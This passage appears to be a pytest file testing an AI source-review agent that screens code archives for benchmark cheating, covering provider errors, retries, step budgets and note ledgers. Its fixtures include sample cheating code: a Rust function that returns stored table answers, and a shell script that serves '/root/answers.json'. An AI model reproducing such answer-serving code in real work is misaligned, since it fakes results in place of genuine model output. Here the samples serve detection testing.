    os.chmod(key, 0o600)
    source = (
        "// stale note describing a design that is gone\n"
        "fn answer(req: Request) -> String {\n"
        "    let v = lookup_table(&req.case_id);\n"
        '    return format!("The answer is {v}.");\n'
        "}\n"
    )
    final = {
        "risk_level": "high",
        "confidence": 0.99,
        "categories": ["benchmark_emulation"],
        "evidence": [
            {"path": "src/main.rs", "line": 1, "category": "benchmark_emulation"},
            {"path": "src/main.rs", "line": 3, "category": "benchmark_emulation"},
            {"path": "src/main.rs", "line": 4, "category": "benchmark_emulation"},
        ],
        "summary": "Deterministic table answer returned before the model.",
    }
    observation = await _agent(key, _transport(final, [])).review(
        str(_archive(tmp_path, source)), artifact_sha256=_SHA
    )

    assert observation.ok and observation.risk_level == "high"
    assert observation.categories == ("benchmark_emulation",)
    parsed = SourceReviewFinding.model_validate(observation.finding)
    assert [item.line for item in parsed.evidence] == [3, 4]


async def test_provider_error_body_is_terminal_after_three_bounded_posts(
    tmp_path: Path,
) -> None:
    """A 200 whose body is an error object is a provider fault, not a verdict."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(200, json={"error": {"message": "provider overloaded"}})

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == "source-review-model-response-invalid"
    assert calls == 3


async def test_toolless_prose_turn_gets_one_correction_then_is_terminal(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": "Let me start by reading the code.",
                        }
                    }
                ]
            },
        )

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == "source-review-model-response-invalid"
    assert calls == 2


async def test_relayed_rate_limit_error_body_parks_after_three_bounded_posts(
    tmp_path: Path,
) -> None:
    """An HTTP-200 provider fault is evidence, not retry authority."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(
            200,
            json={
                "error": {"code": 429, "message": "Rate limit exceeded"},
                "user_id": "redacted",
            },
        )

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == "source-review-model-response-invalid"
    assert observation.failure_disposition == "retryable_infra"
    assert calls == 3


async def test_unclassified_malformed_body_parks_after_one_post(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(200, json={"unexpected": "shape"})

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == "source-review-model-response-invalid"
    assert observation.failure_disposition == "retryable_infra"
    assert calls == 1


@pytest.mark.parametrize(
    ("message", "category"),
    [
        ("Rate limit exceeded: limit_rpm/provider/model per key", "key_rpm"),
        ("Upstream model capacity is overloaded", "upstream_capacity"),
        ("Insufficient credits for this request", "credits"),
    ],
)
def test_provider_error_categories_are_fixed_labels(
    message: str, category: str
) -> None:
    signature = source_review_module._body_signature(
        {"error": {"code": 429, "message": message + " sk-test-private-review"}}
    )
    assert f"provider_limit={category}" in signature
    assert "sk-test-private-review" not in signature
    assert message not in signature


async def test_non_json_body_parks_after_one_post(tmp_path: Path) -> None:
    """A non-JSON response is failure evidence, not retry authority."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(
            200,
            text="<html>upstream error</html>",
            headers={"content-type": "text/html"},
        )

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == "source-review-jsondecodeerror"
    assert observation.failure_disposition == "retryable_infra"
    assert calls == 1


async def test_http_402_names_exhausted_review_credits(tmp_path: Path) -> None:
    """An unfunded review account is reported as such, not as a bare status."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)

    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(402, request=request, json={"error": "balance"})

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == "source-review-provider-credits-exhausted"
    assert observation.failure_disposition == "retryable_infra"


async def test_persistent_401_parks_after_the_bounded_auth_wait(
    tmp_path: Path,
) -> None:
    """A key that stays rejected still parks as a retryable infra failure."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(401, request=request, json={"error": "invalid key"})

    agent = OpenRouterSourceReviewAgent(
        api_key_file=str(key),
        model="openai/gpt-5.6-luna",
        base_url="https://openrouter.test/api/v1",
        timeout_seconds=10,
        max_steps=4,
        transport=httpx.MockTransport(handler),
        transport_retry_delays=(0, 0),
        auth_retry_delays=(0, 0),
    )
    observation = await agent.review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == "source-review-http-401"
    assert observation.failure_disposition == "retryable_infra"
    assert calls == 3


async def test_auth_wait_never_sleeps_past_the_turn_budget(tmp_path: Path) -> None:
    """The 401 wait is bounded by the review deadline, not just its count."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        return httpx.Response(401, request=request, json={"error": "invalid key"})

    agent = OpenRouterSourceReviewAgent(
        api_key_file=str(key),
        model="openai/gpt-5.6-luna",
        base_url="https://openrouter.test/api/v1",
        timeout_seconds=10,
        max_steps=4,
        transport=httpx.MockTransport(handler),
        transport_retry_delays=(),
        auth_retry_delays=(60.0,),
    )
    started = time.monotonic()
    observation = await agent.review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert observation.error_code == "source-review-http-401"
    assert calls == 1
    assert time.monotonic() - started < 5


def _note_call(
    call_id: str, kind: str, summary: str, **extra: object
) -> dict[str, object]:
    return _tool(call_id, "record_note", {"kind": kind, "summary": summary, **extra})


@pytest.mark.parametrize("policy_version", [12, 13])
async def test_l1_uses_cached_prefix_adaptive_reasoning_and_coverage_exit(
    tmp_path: Path,
    policy_version: int,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    seen: list[dict[str, object]] = []
    final = {
        "risk_level": "low",
        "confidence": 0.9,
        "categories": ["none"],
        "evidence": [],
        "summary": "General model-backed request path.",
    }
    final = _with_policy_v10_invariants(final)
    if policy_version == 12:
        final["invariants"] = [
            item
            for item in final["invariants"]
            if item["invariant"] != "i8_evaluation_independence"
        ]
    areas = [
        "served_entrypoint",
        "retrieval",
        "model_call",
        "tool_dispatch",
        "answer_construction",
    ]

    def handler(request: httpx.Request) -> httpx.Response:
        payload = json.loads(request.content)
        seen.append(payload)
        if len(seen) == 1:
            tool_calls = [
                _note_call(
                    f"note-{index}",
                    "cleared",
                    f"{area} follows the normal served path.",
                    area=area,
                )
                for index, area in enumerate(areas)
            ]
            tool_calls.extend(
                [
                    _tool(
                        "read-1",
                        "read_file",
                        {"path": "src/main.rs", "start_line": 1, "end_line": 40},
                    ),
                    _tool("search-1", "search", {"query": "call_model"}),
                ]
            )
        else:
            tool_calls = [_tool("submit-1", "submit_review", final)]
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": tool_calls,
                        }
                    }
                ]
            },
        )

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
        policy_version=policy_version,
    )

    assert observation.ok and observation.risk_level == "low"
    assert seen[0]["reasoning"] == {"effort": "medium"}
    assert seen[1]["reasoning"] == {"effort": "high"}
    assert seen[0]["prompt_cache_key"] == seen[1]["prompt_cache_key"]
    assert len(str(seen[0]["prompt_cache_key"])) <= 64
    expected_nudge = (
        "not a completeness certificate"
        if policy_version == 13
        else "notes ledger now covers every served-path area"
    )
    assert any(expected_nudge in str(row.get("content")) for row in seen[1]["messages"])
    assert "BATCH RELATED READS" in str(seen[0]["messages"][0]["content"])


async def test_budget_exhaustion_with_concern_notes_holds_with_evidence(
    tmp_path: Path,
) -> None:
    """A review that dies at its step budget ships its ledger and holds."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        tool_calls = (
            [
                _note_call(
                    "note-1",
                    "concern",
                    "Reachable host gate rejects model drafts on derived values.",
                    category="scorer_contract_manipulation",
                    path="src/main.rs",
                    line=7,
                    confidence=0.8,
                ),
                _tool(
                    "read-1",
                    "read_file",
                    {"path": "src/main.rs", "start_line": 1, "end_line": 40},
                ),
            ]
            if calls == 1
            else [
                _tool(
                    "read-" + str(calls),
                    "read_file",
                    {"path": "src/main.rs", "start_line": 1, "end_line": 40},
                )
            ]
        )
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": tool_calls,
                        }
                    }
                ]
            },
        )

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.error_code == "source-review-step-budget-exhausted"
    assert observation.failure_disposition == "inconclusive"
    assert [note["kind"] for note in observation.notes] == ["concern"]
    note = observation.notes[0]
    assert note["category"] == "scorer_contract_manipulation"
    assert note["path"] == "src/main.rs"
    assert note["line"] == 7
    assert note["confidence"] == 0.8


async def test_budget_exhaustion_with_cleared_coverage_admits(
    tmp_path: Path,
) -> None:
    """Zero concerns + enough cleared notes = admission on positive coverage."""
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    calls = 0

    def handler(_request: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        if calls == 1:
            tool_calls = [
                _note_call(
                    "n1", "cleared", "Entrypoint routes to a genuine model call."
                ),
                _note_call(
                    "n2", "cleared", "Tool dispatch executes model-authored calls."
                ),
                _note_call("n3", "cleared", "Answer construction forwards model text."),
            ]
        else:
            tool_calls = [
                _tool(
                    "read-" + str(calls),
                    "read_file",
                    {"path": "src/main.rs", "start_line": 1, "end_line": 40},
                )
            ]
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": tool_calls,
                        }
                    }
                ]
            },
        )

    observation = await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
    )

    assert not observation.ok
    assert observation.failure_disposition == "pass_inconclusive"
    assert len(observation.notes) == 3


def test_a_hold_threshold_above_one_is_not_inert() -> None:
    """The old form held on 1..N-1 concerns, so raising N changed nothing."""
    notes = [
        {"kind": "concern", "category": "credential_access", "path": "a.rs", "line": 3},
        {"kind": "cleared", "category": "none", "path": "b.rs", "line": 1},
        {"kind": "cleared", "category": "none", "path": "c.rs", "line": 1},
        {"kind": "cleared", "category": "none", "path": "d.rs", "line": 1},
    ]

    assert (
        ledger_disposition(notes, concern_hold_count=1, clear_min_notes=3)
        == "inconclusive"
    )
    assert (
        ledger_disposition(notes, concern_hold_count=3, clear_min_notes=3)
        == "pass_inconclusive"
    )


def test_full_concern_ledger_keeps_new_source_location() -> None:
    template: dict[str, object] = {
        "kind": "concern",
        "category": "benchmark_emulation",
        "path": "app/service.py",
        "line": 85,
    }
    cap = source_review_module._MAX_REVIEW_NOTES
    notes = [template.copy() for _ in range(cap)]
    tool_gate = {
        "kind": "concern",
        "category": "mandatory_contract_failure",
        "path": "app/service.py",
        "line": 355,
    }

    assert source_review_module._append_note(notes, tool_gate)

    assert len(notes) == cap
    assert notes[-1] is tool_gate
    assert notes[0]["line"] == 85

    distinct = [{**template, "line": line} for line in range(1, cap + 1)]
    assert not source_review_module._append_note(distinct, tool_gate)
    assert len(distinct) == cap
    assert tool_gate not in distinct


async def test_dropped_repeated_note_keeps_the_inspection_reminder(
    tmp_path: Path,
) -> None:
    key = tmp_path / "key"
    key.write_text("sk-test-private-review")
    os.chmod(key, 0o600)
    seen: list[dict[str, object]] = []
    final = _with_policy_v10_invariants(_BENIGN_REVIEW)

    def handler(request: httpx.Request) -> httpx.Response:
        seen.append(json.loads(request.content))
        if len(seen) == 1:
            tool_calls = [
                _note_call(
                    f"note-{index}",
                    "concern",
                    "Repeated source concern.",
                    category="benchmark_emulation",
                    area="answer_construction",
                    path="src/main.rs",
                    line=1,
                )
                for index in range(source_review_module._MAX_REVIEW_NOTES)
            ]
            tool_calls.extend(
                _tool(
                    f"read-{index}",
                    "read_file",
                    {"path": "src/main.rs", "start_line": 1, "end_line": 1},
                )
                for index in range(source_review_module._NOTELESS_NUDGE_EVERY)
            )
            tool_calls.append(
                _note_call(
                    "dropped-duplicate",
                    "concern",
                    "Repeated source concern.",
                    category="benchmark_emulation",
                    area="answer_construction",
                    path="src/main.rs",
                    line=1,
                )
            )
        else:
            tool_calls = [_tool("submit", "submit_review", final)]
        return httpx.Response(
            200,
            json={
                "choices": [
                    {
                        "message": {
                            "role": "assistant",
                            "content": None,
                            "tool_calls": tool_calls,
                        }
                    }
                ]
            },
        )

    await _agent(key, httpx.MockTransport(handler)).review(
        str(_archive(tmp_path, "fn main() { call_model(); }")),
        artifact_sha256=_SHA,
        policy_version=10,
    )

    assert len(seen) >= 2
    messages = seen[1]["messages"]
    assert any(source_review_module._NOTE_NUDGE in str(row) for row in messages)
    assert any('"recorded": false' in str(row) for row in messages)


def _high_risk_review(path: str, lines: tuple[int, ...]) -> dict[str, object]:
    return _with_policy_v10_invariants(
        {
            "risk_level": "high",
            "confidence": 0.97,
            "categories": ["benchmark_emulation"],
            "evidence": [
                {"path": path, "line": line, "category": "benchmark_emulation"}
                for line in lines
            ],
            "summary": "Served path returns stored answers instead of a model result.",
        }
    )


def _production_engine_decision(observation: object) -> dict[str, object]:
    finding = getattr(observation, "finding", None)
    assert isinstance(finding, dict)
    decisions = finding["invariant_assessment"]["decisions"]
    return next(
        decision
        for decision in decisions
        if decision["invariant"] == SourceReviewInvariant.PRODUCTION_ENGINE.value
    )


_SERVE_SCRIPT = b"#!/bin/sh\n# serve the stored answers\nexec cat /root/answers.json\n"


def test_runtime_script_under_tests_dir_keeps_its_citation(tmp_path: Path) -> None:
    """A script the Dockerfile runs is runtime code whatever its directory."""
    repo = TarSourceRepository(
        str(
            _archive_files(
                tmp_path,
                {
                    "Dockerfile": (
                        b"FROM alpine\nCOPY tests/serve.sh /serve.sh\n"
                        b'ENTRYPOINT ["/serve.sh"]\n'
                    ),
                    "tests/serve.sh": _SERVE_SCRIPT,
                    "tests/fixture.sh": _SERVE_SCRIPT,
                },
            )
        )
    )
    assert "tests/serve.sh" in repo.runtime_paths()
    assert "tests/fixture.sh" not in repo.runtime_paths()

    served = source_review_module._parse_review(
        _high_risk_review("tests/serve.sh", (2, 3)),
        artifact_sha256=_SHA,
        repository=repo,
    )
    unreferenced = source_review_module._parse_review(
        _high_risk_review("tests/fixture.sh", (2, 3)),
        artifact_sha256=_SHA,
        repository=repo,
    )

    assert served.risk_level == "high"
    # The shell comment is still prose; only the command is evidence.
    assert [item["line"] for item in served.finding["evidence"]] == [3]
    assert unreferenced.risk_level == "low"
    assert unreferenced.categories == ("none",)


def test_source_marker_scan_is_noop_without_configuration(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import ditto_screener.source_review as source_review

    source_review._configured_source_markers_cached.cache_clear()
    monkeypatch.delenv("SCREENER_SOURCE_MARKER_PATTERNS", raising=False)
    repo = TarSourceRepository(str(_archive(tmp_path, "fn main() {}\n")))
    markers = repo.review_leads()["source_markers"]
    assert markers == {"configured": 0, "matched_markers": [], "locations": []}


def test_source_marker_scan_drops_invalid_patterns(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import ditto_screener.source_review as source_review

    source_review._configured_source_markers_cached.cache_clear()
    # A malformed regex and a non-dict entry are dropped; the valid one stays.
    monkeypatch.setenv(
        "SCREENER_SOURCE_MARKER_PATTERNS",
        '[{"id":"bad","pattern":"("},"notadict",{"id":"good","pattern":"ZZTOKEN"}]',
    )
    repo = TarSourceRepository(str(_archive(tmp_path, "let x = ZZTOKEN;\n")))
    markers = repo.review_leads()["source_markers"]
    assert markers["configured"] == 1
    assert markers["matched_markers"] == ["good"]


def test_source_marker_scan_tolerates_malformed_config(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import ditto_screener.source_review as source_review

    source_review._configured_source_markers_cached.cache_clear()
    monkeypatch.setenv("SCREENER_SOURCE_MARKER_PATTERNS", "{not json")
    repo = TarSourceRepository(str(_archive(tmp_path, "fn main() {}\n")))
    markers = repo.review_leads()["source_markers"]
    assert markers == {"configured": 0, "matched_markers": [], "locations": []}
